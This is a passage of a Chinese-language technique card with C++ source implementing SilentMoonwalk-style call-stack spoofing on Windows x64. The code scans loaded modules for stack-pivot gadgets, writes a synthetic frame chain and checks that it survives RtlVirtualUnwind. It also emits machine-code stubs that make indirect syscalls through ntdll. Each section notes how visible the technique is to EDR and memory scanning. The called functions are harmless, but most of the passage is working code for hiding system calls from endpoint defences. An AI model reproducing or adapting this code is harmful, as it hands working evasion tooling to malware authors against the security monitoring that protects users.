                    if (x != 0 && x % 16 == 8 && gadgetLookupOk(va, m.base) && isExecCommitted(va)) {
                        gs.addRsp = va; gs.addImm = x; gs.addRva = va - m.base;
                        emitLog(1, "INFO", "gadget.located", 0, "kind=add_rsp mod=" + m.label + " imm=" + fmtHex(x) + " rva=" + fmtHex(gs.addRva));
                    }
                }
            }
        }
    }
    if (required && (gs.popRsp == 0 || gs.addRsp == 0)) {  // poprsp/addsp 模式两种桥接成分都先备齐，切哪种都安全
        emitLog(2, "WARN", "gadget.located", 3, "required stack pivot gadget missing");  // 找不到不硬凑其他指令字节
        throw CardError(3, "E_VERIFY", "pop rsp or add rsp,X gadget not found in .pdata ranges");
    }
    if (!required && (gs.popRsp == 0 || gs.addRsp == 0)) {  // rtlrestore 模式容忍 gadget 缺失并记 WARN
        emitLog(2, "WARN", "gadget.located", 0, "pivot gadget absent but unused under rtlrestore");
    }
    return gs;
}
```
条件：见卡头前提；gadget 必须同时满足落在某个 `RUNTIME_FUNCTION` 区间内、`RtlLookupFunctionEntry` 查得到、所在页可执行且 `add rsp, X` 的 `X % 16 == 8`。
检测/噪声：全程只读扫描已加载模块 `.text` 与 `.pdata`，不修改代码字节、不触发 `VirtualProtect`；日志只输出模块名、imm 与 RVA，不输出绝对地址。实际跳转前会在正式模式做 CFG 预检，避免间接跳被控制流防护拦截（原始 `FF E0` 未插桩但保持保守边界）。

### 10. 进程缓解策略预检与栈区间页属性/边界检查

`queryMitigations` 通过 SDK 10.0.22621 自带的 `GetProcessMitigationPolicy` 结构查询 CET 用户影子栈（含策略查询失败时 `cetKnown=false` 的 fail-closed 处理）、CFG 与 ACG：正式模式任一命中即分别记 `cet.reject`/`cfg.reject`/`acg.reject` 并退出 3（`E_VERIFY`），`--selftest` 只记录不拒绝。`checkStackRange` 在 `requireTeb=true` 时核对 TEB `StackLimit..StackBase` 界限、`synthTopRsp` 下方 32 KiB 余量与保留区顶端到参考 `Rsp` 的 16 KiB 间隔，并对覆盖的每一页用 `VirtualQuery` 检查 `MEM_COMMIT`、可写且无 `PAGE_GUARD`/`PAGE_NOACCESS`。

```cpp
// SilentMoonwalk栈帧构造.cpp 第 10/16 段：进程缓解策略预检与栈区间页属性/边界检查
struct MitigationState { bool cet = false, cfg = false, acg = false, cetKnown = false; };  // 进程缓解开关快照
MitigationState queryMitigations(bool selftest) {
    MitigationState st; PROCESS_MITIGATION_USER_SHADOW_STACK_POLICY ss{};  // SDK 定义结构，禁止自造位布局
    BOOL okSs = GetProcessMitigationPolicy(GetCurrentProcess(), ProcessUserShadowStackPolicy, &ss, sizeof(ss));
    st.cetKnown = (okSs != FALSE); st.cet = (okSs && ss.EnableUserShadowStack != 0);  // 查询失败视为未知并 fail-closed
    PROCESS_MITIGATION_CONTROL_FLOW_GUARD_POLICY cfg{};  // CFG 策略结构：EnableControlFlowGuard 字段
    BOOL okCfg = GetProcessMitigationPolicy(GetCurrentProcess(), ProcessControlFlowGuardPolicy, &cfg, sizeof(cfg));
    st.cfg = (okCfg && cfg.EnableControlFlowGuard != 0);
    PROCESS_MITIGATION_DYNAMIC_CODE_POLICY acg{};  // 动态代码策略结构：ProhibitDynamicCode 禁止改 RX
    BOOL okAcg = GetProcessMitigationPolicy(GetCurrentProcess(), ProcessDynamicCodePolicy, &acg, sizeof(acg));
    st.acg = (okAcg && acg.ProhibitDynamicCode != 0);
    emitLog(1, "INFO", "mitigation.checked", 0, "policy: cet=" + std::to_string(st.cet ? 1 : 0) +
        " cet_known=" + std::to_string(st.cetKnown ? 1 : 0) + " cfg=" + std::to_string(st.cfg ? 1 : 0) +
        " acg=" + std::to_string(st.acg ? 1 : 0) + " selftest=" + std::to_string(selftest ? 1 : 0));
    if (!selftest) {  // 正式模式在分配/执行任何跳板之前拦截三类冲突
        if (st.cet || !st.cetKnown) {  // CET 下 call/ret 硬件比对影子栈，改写返回地址必触发 #CP
            emitLog(2, "WARN", "cet.reject", 3, "CET user shadow stack enabled or unknown; live mode refused");
            throw CardError(3, "E_VERIFY", "CET shadow stack policy blocks stack spoofing");
        }
        if (st.cfg) { emitLog(2, "WARN", "cfg.reject", 3, "CFG enabled; live mode refused"); throw CardError(3, "E_VERIFY", "CFG policy enabled"); }
        if (st.acg) { emitLog(2, "WARN", "acg.reject", 3, "ACG enabled; dynamic code refused"); throw CardError(3, "E_VERIFY", "ACG blocks dynamic code"); }
    }
    return st;
}
bool checkStackRange(uint64_t base, uint64_t bytes, uint64_t refRsp, uint64_t topRsp, bool requireTeb) {
    if (bytes == 0 || bytes > 1048576 || (base & 7) != 0 || base > UINT64_MAX - bytes ||
        topRsp < base || topRsp >= base + bytes || (topRsp & 7) != 0) {  // 基本数值与对齐检查先行
        emitLog(2, "WARN", "stack.reject", 3, "stack range numeric/alignment check failed", "E_VERIFY");
        return false;
    }
    uint64_t end = base + bytes;  // 区间末端（半开区间不含）
    if (requireTeb) {  // 默认模式要求整块合成区位于当前线程 TEB 栈范围内
        ULONG_PTR lo = 0, hi = 0; GetCurrentThreadStackLimits(&lo, &hi);  // kernel32 导出 TEB 栈上下限
        if (base < static_cast<uint64_t>(lo) || end > static_cast<uint64_t>(hi) ||
            static_cast<uint64_t>(topRsp) - static_cast<uint64_t>(lo) < 32768) {  // synthTopRsp 距 StackLimit 至少 32 KiB
            emitLog(2, "WARN", "stack.reject", 3, "synthetic range outside TEB bounds or low margin <32KiB", "E_VERIFY");
            return false;
        }
        if (refRsp <= end || refRsp - end < 16384) {  // 合成区顶端上方须与活跃 C++ 帧保持至少 16 KiB 间隔
            emitLog(2, "WARN", "stack.reject", 3, "insufficient margin below active C++ stack frame", "E_VERIFY");
            return false;
        }
    } else if (topRsp - base < 8192) {  // --alloc-stack 模式也至少保留 8 KiB 向下生长空间供桥接/内核使用
        emitLog(2, "WARN", "stack.reject", 3, "self-allocated stack downward margin <8KiB", "E_VERIFY");
        return false;
    }
    uint64_t firstPg = base & ~0xFFFULL, lastPg = (end - 1) & ~0xFFFULL;  // 逐页覆盖 [base, end)，不漏边界页
    for (uint64_t pg = firstPg; ; pg += 4096ULL) {
        MEMORY_BASIC_INFORMATION mbi{};
        if (!VirtualQuery(reinterpret_cast<const void*>(pg), &mbi, sizeof(mbi)) || mbi.State != MEM_COMMIT ||
            (mbi.Protect & (PAGE_GUARD | PAGE_NOACCESS)) != 0) {  // 保护页/未提交页/不可访问页一律拒绝
            emitLog(2, "WARN", "stack.reject", 3, "stack page not committed or guarded", "E_VERIFY"); return false;
        }
        DWORD baseProt = mbi.Protect & 0xFF;  // 要求可写数据页（栈页正常为 PAGE_READWRITE）
        if (baseProt != PAGE_READWRITE && baseProt != PAGE_WRITECOPY) {
            emitLog(2, "WARN", "stack.reject", 3, "stack page not writable", "E_VERIFY"); return false;
        }
        if (pg == lastPg) break;  // 到达最后一页后退出，防止 pg+4096 回绕死循环
    }
    emitLog(1, "INFO", "stack.bounds", 0, "stack region ok: bytes=" + std::to_string(bytes) +
        " teb_checked=" + (requireTeb ? "1" : "0") + " alloc_mode=" + (requireTeb ? "0" : "1"), nullptr, static_cast<long long>(bytes));
    return true;
}
```
条件：见卡头前提；正式模式拒绝 CET 影子栈（或策略不可查）、CFG、ACG；`checkStackRange` 的 TEB 模式下 `base >= StackLimit`、`end <= StackBase`、`topRsp - StackLimit >= 32 KiB`、`refRsp - end >= 16 KiB` 且每页可写无保护页。`--selftest` 故意传入越界地址触发一次 `stack.reject` 属于预期负向测试日志。
检测/噪声：`GetProcessMitigationPolicy`、`GetCurrentThreadStackLimits`、`VirtualQuery` 均为本进程只读查询；ETW-TI 若采集 `VirtualQuery` 行为可见查询者进程与自身地址，不产生远程内存或跨进程句柄事件。

### 11. 合成帧链写入构建器 `buildSyntheticChain`

构建器在指定预留区 `[regionLo, regionHi)` 内写入一条满足 `.pdata` 展开的合成链：先把 `RestoreStub` 写入 `[topRsp]`、把第 1 帧返回点写入 `[topRsp + 8]`、把第 5 个及以后参数写到 `[topRsp + 0x28 + j*8]`，再用真实 `RtlVirtualUnwind` 探测确认 ntdll 桩展开一步落到 `RestoreStub` 且叶桩展开一步落到第 1 个伪造帧。随后从内到外对每帧写入下一个返回点（最外层写 `0` 终止符）和 RBP 链值（非最外层写下一帧合成区指针，最外层写真实调用方 RBP），所有槽位都做 8 字节对齐、区间越界与已用区间重叠检查，失败统一抛 `chain.reject`（退出 3 `E_VERIFY`）。

```cpp
// SilentMoonwalk栈帧构造.cpp 第 11/16 段：合成帧链写入构建器 buildSyntheticChain
struct ChainPlan {  // 构建结果摘要：供独立校验器核对，不含任何写后绕过验证的捷径
    uint64_t topRsp = 0, initRbp = 0, stubOutRbp = 0, maxWrittenEnd = 0;
    std::vector<uint64_t> expectedRbpAfter;  // 第 i 帧展开完成后预期的 Rbp 值（逐帧核对 RBP 链）
};
[[noreturn]] void rejectChain(const std::string& why) {  // 统一记 chain.reject 并以 E_VERIFY(3) 抛出
    emitLog(2, "WARN", "chain.reject", 3, "chain layout/unwind mismatch: " + why, "E_VERIFY");
    throw CardError(3, "E_VERIFY", "chain rejected: " + why);
}
void writeQ(uint64_t addr, uint64_t val) { std::memcpy(reinterpret_cast<void*>(addr), &val, 8); }  // 已校验边界后写 8 字节
bool overlapAny(const std::vector<std::pair<uint64_t, uint64_t>>& used, uint64_t lo, uint64_t hi) {
    for (const auto& iv : used) if (lo < iv.second && iv.first < hi) return true;  // 半开区间相交判定
    return false;
}
ChainPlan buildSyntheticChain(uint64_t regionLo, uint64_t regionHi, uint64_t topRsp,
    uint64_t syscallRip, uint64_t restoreStubAddr, const std::vector<FrameInfo>& frames,
    const std::vector<uint64_t>& stackArgs, uint64_t realSavedRbp, uint64_t initRbp) {
    if (regionLo >= regionHi || regionHi - regionLo > 1048576 || (topRsp & 0xF) != 8 ||
        topRsp < regionLo || regionHi - topRsp < 0x100) rejectChain("topRsp alignment or region bounds invalid");
    if (frames.empty() || frames.size() > static_cast<size_t>(kMaxStackDepth) || stackArgs.size() > 4)
        rejectChain("frame count or stack arg count out of range");
    SecureZeroMemory(reinterpret_cast<void*>(regionLo), static_cast<SIZE_T>(regionHi - regionLo));  // 先清零预留区消除旧栈残留
    std::vector<std::pair<uint64_t, uint64_t>> used;  // 记录不可被伪造槽覆盖的区域及已分配槽位
    used.emplace_back(topRsp, topRsp + 8); used.emplace_back(topRsp + 8, topRsp + 16);  // [topRsp]=RestoreStub、[+8]=F0返回点
    writeQ(topRsp, restoreStubAddr); writeQ(topRsp + 8, frames[0].retAddr);  // 写入叶子返回目标与第 0 伪造帧返回点
    uint64_t maxEnd = topRsp + 16;
    for (size_t j = 0; j < stackArgs.size(); ++j) {  // 写第 5+j 个 ABI 栈参数并保护对应槽位
        uint64_t slot = topRsp + 0x28 + static_cast<uint64_t>(j) * 8;
        if (regionHi - slot < 8) rejectChain("stack arg slot beyond region");  // slot >= topRsp 且上方有 >=0x100 余量
        writeQ(slot, stackArgs[j]); used.emplace_back(slot, slot + 8); maxEnd = slot + 8;
    }
    CONTEXT probe; g_pfnCapture(&probe);  // 用真实展开器探测 ntdll 桩与 RestoreStub 两步落点
    probe.Rip = syscallRip; probe.Rsp = topRsp; probe.Rbp = initRbp;
    if (!unwindStep(probe, regionLo, regionHi) || probe.Rip != restoreStubAddr || probe.Rsp != topRsp + 8)
        rejectChain("ntdll stub unwind did not land on RestoreStub at topRsp+8");
    uint64_t stubOutRbp = probe.Rbp; DWORD64 tmpBase = 0;  // 记录 ntdll 桩展开后的 RBP（正常不变）
    if (g_pfnLookup(restoreStubAddr, &tmpBase, nullptr) != nullptr) rejectChain("restore stub unexpectedly has .pdata (not leaf)");
    if (!unwindStep(probe, regionLo, regionHi) || probe.Rip != frames[0].retAddr || probe.Rsp != topRsp + 16)
        rejectChain("leaf RestoreStub unwind did not land on frame[0] at topRsp+16");
    uint64_t curBodyRsp = topRsp + 16, curRbp = stubOutRbp;  // F0 展开起始的 body RSP 与 RBP
    ChainPlan plan; plan.topRsp = topRsp; plan.initRbp = initRbp; plan.stubOutRbp = stubOutRbp;  // 填基础摘要字段
    const size_t k = frames.size();
    for (size_t i = 0; i < k; ++i) {
        const FrameInfo& f = frames[i];  // 第 i 个线性 UNWIND 模型；body RSP 加 B 即返回地址槽
        if (f.frameBytes > 16384 || curBodyRsp < regionLo || f.frameBytes > regionHi - curBodyRsp)
            rejectChain("frame body range outside region");
        uint64_t retSlot = curBodyRsp + f.frameBytes;  // 返回槽绝对地址 = 当前 body RSP + 帧调整量 B
        if (regionHi - retSlot < 8 || (retSlot & 7) != 0 || overlapAny(used, retSlot, retSlot + 8))
            rejectChain("return slot misaligned, out of bounds or overlaps protected/used slots");
        uint64_t rbpSlot = 0; uint64_t nextRbp = curRbp;
        if (f.hasRbpSlot) {  // 该帧含 PUSH_NONVOL RBP 时计算保存 RBP 的精确槽地址
            if (f.rbpSlotRel < 0 || static_cast<uint64_t>(f.rbpSlotRel) > f.frameBytes - 8) rejectChain("bad rbp slot offset");
            rbpSlot = curBodyRsp + static_cast<uint64_t>(f.rbpSlotRel);
            if (regionHi - rbpSlot < 8 || overlapAny(used, rbpSlot, rbpSlot + 8) ||
                (rbpSlot < retSlot + 8 && retSlot < rbpSlot + 8)) rejectChain("RBP slot overlaps return or protected slot");
            nextRbp = (i + 1 < k) ? (retSlot + 8) : realSavedRbp;  // 非最外层指向下一层帧起点，最外层回真实 RBP
            if (i + 1 < k && (nextRbp < regionLo || nextRbp >= regionHi)) rejectChain("next RBP chain pointer outside region");
        }
        uint64_t nextRip = (i + 1 < k) ? frames[i + 1].retAddr : 0;  // 最外层写 0 终止后续回溯
        writeQ(retSlot, nextRip);  // 先写返回地址槽
        if (f.hasRbpSlot) { writeQ(rbpSlot, nextRbp); used.emplace_back(rbpSlot, rbpSlot + 8); }  // 再写 RBP 链槽
        used.emplace_back(retSlot, retSlot + 8); plan.expectedRbpAfter.push_back(nextRbp);  // 登记预期 RBP
        curBodyRsp = retSlot + 8; curRbp = nextRbp;  // 推进到下一帧展开起点
        if (retSlot + 8 > maxEnd) maxEnd = retSlot + 8;
    }
    plan.maxWrittenEnd = maxEnd;  // 记录实际写到的最高地址供栈余量复核
    emitLog(1, "INFO", "chain.built", 0, "synthetic frames written: depth=" + std::to_string(k) +
        " stack_args=" + std::to_string(stackArgs.size()), nullptr, static_cast<long long>(maxEnd - topRsp));
    return plan;
}
```
条件：见卡头前提；`topRsp % 16 == 8` 且 `[regionLo, regionHi)` 已清零/可写/无保护页；`restoreStubAddr` 必须无 `.pdata` 覆盖（叶桩）；ntdll 目标桩展开后必须恰好落在 `[topRsp]` 的 `RestoreStub` 上（即展开后 `Rsp == topRsp + 8`），否则拒绝。
检测/噪声：正式模式下写入当前线程栈保留区或 `--alloc-stack` 自建页；所有写入都在跳转前完成，完成后紧接着用独立校验器只读复算。预留区字节数通过日志 `bytes` 字段输出，不输出绝对栈地址。

### 12. 独立全链预校验 `verifySyntheticChain` 与白名单参数准备

`verifySyntheticChain` 不依赖构建器中间状态，而是从 `{Rip = GateAddr, Rsp = topRsp, Rbp = InitRbp}` 出发独立调用系统 `RtlLookupFunctionEntry` 与 `RtlVirtualUnwind` 逐帧走完整条链：要求依次得到 `RestoreStub` → 叶展开得到第 0 伪造帧 → 依次得到后续伪造帧返回点 → 最终 `Rip == 0`，且每帧展开后的 `Rsp` 严格按 `prevRsp + frameBytes + 8` 递增并落在预留区内、`Rbp` 等于预置链值。`prepareTargetArgs` 只装配白名单函数参数：`NtQueryInformationProcess` 的 5 参数（第 5 个放栈参数槽，输出写入 `SwitchCtx.InfoBuf/RetLen`）或 `NtClose` 关闭刚由 `CreateEventW` 创建的自建事件句柄。

```cpp
// SilentMoonwalk栈帧构造.cpp 第 12/16 段：独立全链预校验与白名单参数准备
void verifySyntheticChain(const ChainPlan& plan, uint64_t regionLo, uint64_t regionHi,
    uint64_t syscallRip, uint64_t restoreStubAddr, const std::vector<FrameInfo>& frames, const CONTEXT& baseCtx) {
    if (frames.empty() || plan.expectedRbpAfter.size() != frames.size()) rejectChain("plan vector size mismatch");
    CONTEXT ctx = baseCtx;  // 复制真实 CONTEXT，保留合法 SegCs/SegSs/EFlags/非易失寄存器初值
    ctx.Rip = syscallRip; ctx.Rsp = plan.topRsp; ctx.Rbp = plan.initRbp;  // 与跳转后 syscall 瞬间三要素完全一致
    if (!unwindStep(ctx, regionLo, regionHi) || ctx.Rip != restoreStubAddr ||
        ctx.Rsp != plan.topRsp + 8 || ctx.Rbp != plan.stubOutRbp) rejectChain("verify step1 (ntdll stub->RestoreStub) failed");
    DWORD64 restoreIb = 0;  // 确认 RestoreStub 无 .pdata，回溯器才会按叶函数规则处理它
    if (g_pfnLookup(restoreStubAddr, &restoreIb, nullptr) != nullptr) rejectChain("verify: RestoreStub is not leaf");
    if (!unwindStep(ctx, regionLo, regionHi) || ctx.Rip != frames[0].retAddr || ctx.Rsp != plan.topRsp + 16)
        rejectChain("verify step2 (RestoreStub leaf->frame[0]) failed");
    const size_t k = frames.size();  // 逐帧核对真实 .pdata 归属、OS 展开结果与单调性
    for (size_t i = 0; i < k; ++i) {
        const FrameInfo& f = frames[i];
        if (ctx.Rip != f.retAddr || ctx.Rsp < regionLo || ctx.Rsp > regionHi || f.frameBytes > regionHi - ctx.Rsp)
            rejectChain("verify frame Rip/RSP bounds mismatch at depth " + std::to_string(i));
        DWORD64 ib = 0; PRUNTIME_FUNCTION rf = g_pfnLookup(ctx.Rip, &ib, nullptr);  // 必须被 .pdata 覆盖
        if (!rf || ib != f.imageBase || rf->BeginAddress != f.beginRva || ctx.Rip < ib + f.beginRva || ctx.Rip >= ib + f.endRva)
            rejectChain("verify Rip not covered by expected RUNTIME_FUNCTION at index " + std::to_string(i));
        uint64_t prevRsp = ctx.Rsp;  // 保存展开前 body RSP 供差值核对
        if (!unwindStep(ctx, regionLo, regionHi) || ctx.Rsp != prevRsp + f.frameBytes + 8)
            rejectChain("verify RSP monotonic step mismatch at index " + std::to_string(i));
        if (ctx.Rbp != plan.expectedRbpAfter[i]) rejectChain("verify RBP chain mismatch at index " + std::to_string(i));
        uint64_t wantRip = (i + 1 < k) ? frames[i + 1].retAddr : 0;  // 下一层伪造返回点；最外层必须落到 0 终止符
        if (ctx.Rip != wantRip) rejectChain("verify next Rip mismatch at index " + std::to_string(i));
    }
    emitLog(1, "INFO", "chain.verified", 0, "RtlVirtualUnwind verified: stub->leaf->" + std::to_string(k) +
        " fake frames->0 rbp_chain=1");  // 全部命中后才允许后续切换 RSP
}
struct TargetArgs {  // 白名单目标调用参数与临时句柄所有权
    std::vector<uint64_t> stackArgs; HANDLE ownedHandle = nullptr;
};
TargetArgs prepareTargetArgs() {  // 装配 g_ctx.Args 与栈参数向量；不执行任何调用
    TargetArgs t; std::memset(g_ctx.Args, 0, sizeof(g_ctx.Args));  // 清零寄存器参数槽避免残留
    g_ctx.RetLen = 0; SecureZeroMemory(&g_ctx.InfoBuf[0], sizeof(g_ctx.InfoBuf));  // 清零输出缓冲
    if (g_cfg.targetFunc == "NtQueryInformationProcess") {
        // NtQueryInformationProcess(hProcess, infoClass, buf, len, retLen)：5 参，当前进程伪句柄 + 类 0 + 48 字节
        g_ctx.Args[0] = reinterpret_cast<uint64_t>(GetCurrentProcess());  // 伪句柄 -1，只查询自身进程
        g_ctx.Args[1] = 0;  // ProcessBasicInformation（枚举值 0）
        g_ctx.Args[2] = reinterpret_cast<uint64_t>(&g_ctx.InfoBuf[0]);  // 输出写入 SwitchCtx 内置 64 字节区
        g_ctx.Args[3] = 48;  // sizeof(PROCESS_BASIC_INFORMATION) = 48
        t.stackArgs.push_back(reinterpret_cast<uint64_t>(&g_ctx.RetLen));  // 第 5 参数落在合成栈 [synthTopRsp+0x28]
        return t;
    }
    HANDLE h = CreateEventW(nullptr, TRUE, FALSE, nullptr);  // NtClose 分支：仅创建自有匿名手动重置事件
    if (!h || h == INVALID_HANDLE_VALUE) {
        DWORD e = GetLastError(); int rc = e == ERROR_ACCESS_DENIED ? 4 : 2;
        throw CardError(rc, rc == 4 ? "E_PERM" : "E_INTERNAL", "CreateEventW failed: " + winErr(e));
    }
    t.ownedHandle = h; g_ctx.Args[0] = reinterpret_cast<uint64_t>(h);  // 仅关闭刚创建的这个句柄，NtClose 无第 5 栈参数
    return t;
}
```
条件：见卡头前提；预校验必须在目标调用前于合成区原位通过，任何 `Rip`/`Rsp`/`Rbp` 偏差或未映射 `.pdata` 都在切换前退出 3（`chain.reject`）；`NtClose` 仅针对本程序刚创建的测试事件句柄，句柄关闭成功后将所有权标志清空防二次关闭。
检测/噪声：预校验不执行被调用目标代码（`RtlVirtualUnwind` 只读内存与表项）；`CreateEventW` 创建一个无名称同步事件对象（Sysmon/对象审计一般不单独报警，但句柄创建与随后的 `NtClose` 属于正常进程内行为，不打开任何第三方进程句柄）。

### 13. x64 机器码发射辅助与 `PivotStub`/`ExecSyscallStub`/`RestoreStub` 字节生成

MSVC x64 不支持内联汇编，本段在运行时把三段纯手写字节序列写入自有内存页（正式模式 RW 写入后再改 RX；`--selftest` 只在内存向量中校验编码）：
- `PivotStub` 先把入口 `rsp`/`rbp` 存入 `g_ctx.SavedRsp/SavedRbp`；`poprsp`/`addsp` 共用同一字节体（把 `PivotArg` 即 `synthBase` 存到当前栈顶后 `jmp` 到 `.pdata` 覆盖区内的 `pop rsp; ret`），`rtlrestore` 则装入 `&g_restoreCtx` 后尾跳 `ntdll!RtlRestoreContext`。
- `ExecSyscallStub` 全程不触碰 `RSP`（不 push 不 pop）：用 `r11` 作基址依次装入 `RDX/R8/R9/RCX`、`RBP = InitRbp`、`EAX = SSN`，再执行 `4C 8B D1`（`mov r10, rcx`）和从 `[r11+OffGateAddr]` 装入 `r11` 后 `41 FF E3`（`jmp r11`）跳往 ntdll 的 `0F 05 C3` 网关。
- `RestoreStub` 是无 `.pdata` 的叶桩：从 `[r11+SavedRsp]` 恢复 `RSP`、从 `[r11+SavedRbp]` 恢复 `RBP` 后执行 `ret`，不修改 `RAX`，目标 `NTSTATUS` 直接返回 C++ 调用点。

```cpp
// SilentMoonwalk栈帧构造.cpp 第 13/16 段：x64 机器码发射辅助与三类桩字节生成
void emit8(std::vector<uint8_t>& v, uint8_t b) { v.push_back(b); }  // 追加单字节操作码/ModRM
void emit32(std::vector<uint8_t>& v, uint32_t x) {  // 小端追加 32 位立即数/位移
    for (int i = 0; i < 4; ++i) v.push_back(static_cast<uint8_t>((x >> (i * 8)) & 0xFF));
}
void emit64(std::vector<uint8_t>& v, uint64_t x) {  // 小端追加 64 位立即数
    for (int i = 0; i < 8; ++i) v.push_back(static_cast<uint8_t>((x >> (i * 8)) & 0xFF));
}
void emitMovR11Ctx(std::vector<uint8_t>& v, uint64_t ctxAddr) {  // mov r11, imm64（49 BB imm64）
    emit8(v, 0x49); emit8(v, 0xBB); emit64(v, ctxAddr);
}
void emitLoadRegR11(std::vector<uint8_t>& v, int reg, uint32_t disp) {
    // 编码 mov r64, [r11 + disp32]：Mod=10、r/m=3 配 B=1 指向 r11（无 SIB），reg 字段配 R 位扩展到 r8..r15
    uint8_t rex = static_cast<uint8_t>(0x48 | (reg >= 8 ? 0x04 : 0) | 0x01);  // W=1，必要时 R=1，B=1
    uint8_t modrm = static_cast<uint8_t>(0x80 | ((reg & 7) << 3) | 3);        // Mod=2 且 r/m!=4，故不带 SIB 字节
    emit8(v, rex); emit8(v, 0x8B); emit8(v, modrm); emit32(v, disp);
}
void emitStoreRegR11(std::vector<uint8_t>& v, int srcReg, uint32_t disp) {
    // 编码 mov [r11 + disp32], r64：寄存器编号在 ModRM.reg，RSP(4) 在此公式下正确生成 49 89 A3 disp32
    uint8_t rex = static_cast<uint8_t>(0x48 | (srcReg >= 8 ? 0x04 : 0) | 0x01);
    uint8_t modrm = static_cast<uint8_t>(0x80 | ((srcReg & 7) << 3) | 3);
    emit8(v, rex); emit8(v, 0x89); emit8(v, modrm); emit32(v, disp);
}
void emitLoadEaxR11(std::vector<uint8_t>& v, uint32_t disp) {  // mov eax, [r11+disp32]（41 8B 83 disp32，写 EAX 自动清零 RAX 高 32 位）
    emit8(v, 0x41); emit8(v, 0x8B); emit8(v, 0x83); emit32(v, disp);
}
std::vector<uint8_t> buildPivotCode(const std::string& mode, uint64_t ctxAddr) {  // 生成入口跳板机器码（统一无参 NTAPI 入口约定）
    std::vector<uint8_t> v; emitMovR11Ctx(v, ctxAddr);  // r11 = &g_ctx，用于保存现场
    emitStoreRegR11(v, 4, static_cast<uint32_t>(offsetof(SwitchCtx, SavedRsp)));  // 保存跳板入口精确 RSP
    emitStoreRegR11(v, 5, static_cast<uint32_t>(offsetof(SwitchCtx, SavedRbp)));  // 保存跳板入口精确 RBP
    if (mode == "rtlrestore") {  // RtlRestoreContext(&g_restoreCtx, NULL)：一次性恢复 Rip/Rsp/Rbp 与全部通用寄存器
        emitLoadRegR11(v, 1, static_cast<uint32_t>(offsetof(SwitchCtx, RestoreCtxPtr)));  // mov rcx, [r11+RestoreCtxPtr]
        emit8(v, 0x31); emit8(v, 0xD2);  // xor edx, edx：第二参数 ExceptionRecord = NULL
        emitLoadRegR11(v, 0, static_cast<uint32_t>(offsetof(SwitchCtx, RtlRestoreAddr)));  // mov rax, RtlRestoreContext
        emit8(v, 0xFF); emit8(v, 0xE0);  // jmp rax：尾跳进入 RtlRestoreContext，按预置 CONTEXT 落回 ExecSyscallStub
        return v;
    }
    // poprsp 与 addsp 共用入口体：差别仅在合成栈桥接字内容（见 runLive），不在机器码内硬编码
    emit8(v, 0x48); emit8(v, 0x83); emit8(v, 0xEC); emit8(v, 0x10);  // sub rsp, 0x10：在当前栈顶开辟 2 个桥接槽
    emitLoadRegR11(v, 0, static_cast<uint32_t>(offsetof(SwitchCtx, PivotArg)));  // mov rax, PivotArg（synthBase）
    emit8(v, 0x48); emit8(v, 0x89); emit8(v, 0x04); emit8(v, 0x24);  // mov [rsp], rax：栈顶暂存 synthBase 供 pop rsp 弹出
    emitLoadRegR11(v, 0, static_cast<uint32_t>(offsetof(SwitchCtx, PopRspGadget)));  // mov rax, pop rsp;ret 地址
    emit8(v, 0xFF); emit8(v, 0xE0);  // jmp rax：跳进 pop rsp; ret；弹出 synthBase 后 ret 走合成栈桥接字
    return v;
}
std::vector<uint8_t> buildExecCode(uint64_t ctxAddr) {  // 生成间接 syscall 执行桩：全程不读写栈，保持 RSP=synthTopRsp
    std::vector<uint8_t> v; emitMovR11Ctx(v, ctxAddr);  // r11 作只读基址，直到最后一条才覆盖 r11
    emitLoadRegR11(v, 2, static_cast<uint32_t>(offsetof(SwitchCtx, Args) + 8));   // RDX = Args[1]
    emitLoadRegR11(v, 8, static_cast<uint32_t>(offsetof(SwitchCtx, Args) + 16));  // R8 = Args[2]
    emitLoadRegR11(v, 9, static_cast<uint32_t>(offsetof(SwitchCtx, Args) + 24));  // R9 = Args[3]
    emitLoadRegR11(v, 1, static_cast<uint32_t>(offsetof(SwitchCtx, Args)));       // RCX = Args[0]（最后装避免被覆盖）
    emitLoadRegR11(v, 5, static_cast<uint32_t>(offsetof(SwitchCtx, InitRbp)));    // RBP = InitRbp（合成链初始 RBP）
    emitLoadEaxR11(v, static_cast<uint32_t>(offsetof(SwitchCtx, Ssn)));           // EAX = SSN（32 位装入清高位）
    emit8(v, 0x4C); emit8(v, 0x8B); emit8(v, 0xD1);  // mov r10, rcx：按 syscall ABI 把第 1 参数复制进 r10
    emitLoadRegR11(v, 11, static_cast<uint32_t>(offsetof(SwitchCtx, GateAddr)));  // mov r11, GateAddr（最后覆盖 r11）
    emit8(v, 0x41); emit8(v, 0xFF); emit8(v, 0xE3);  // jmp r11：落入 ntdll 桩内 syscall; ret（R11 即内核返回标志寄存器惯例）
    return v;
}
std::vector<uint8_t> buildRestoreCode(uint64_t ctxAddr) {  // 生成叶子恢复桩：由 ntdll 的 ret 跳入，复位现场并返回 C++
    std::vector<uint8_t> v; emitMovR11Ctx(v, ctxAddr);  // 用易失寄存器 r11 做地址基址，不动 RAX（NTSTATUS 返回值）
    emitLoadRegR11(v, 4, static_cast<uint32_t>(offsetof(SwitchCtx, SavedRsp)));  // mov rsp, SavedRsp：瞬间切回原 C++ 栈
    emitLoadRegR11(v, 5, static_cast<uint32_t>(offsetof(SwitchCtx, SavedRbp)));  // mov rbp, SavedRbp：恢复入口 RBP
    emit8(v, 0xC3);  // ret：弹出 [SavedRsp] 处的 C++ 返回地址并令 RSP=SavedRsp+8，NTSTATUS 留在 RAX
    return v;
}
```
条件：见卡头前提；`SwitchCtx` 字段偏移全部经 `offsetof` 计算且 `sizeof(SwitchCtx)` 远小于 4 KiB，每个桩长度均远小于 64 字节（调用方按 0x400 间隔摆放三段代码不会互相覆盖）。
检测/噪声：字节生成函数本身只操作 `std::vector` 内存；写入进程私有 RW 页再改 RX 时才产生 `VirtualAlloc`/`VirtualProtect` 行为（见第 14 段），内存扫描可见私有可执行内存中的 `4C 8B D1`（`mov r10, rcx`）与非 ntdll 基址的 syscall 跳板特征。

### 14. 窗口内向量化异常处理、RAII 清理守卫与 RW→RX 跳板页装载

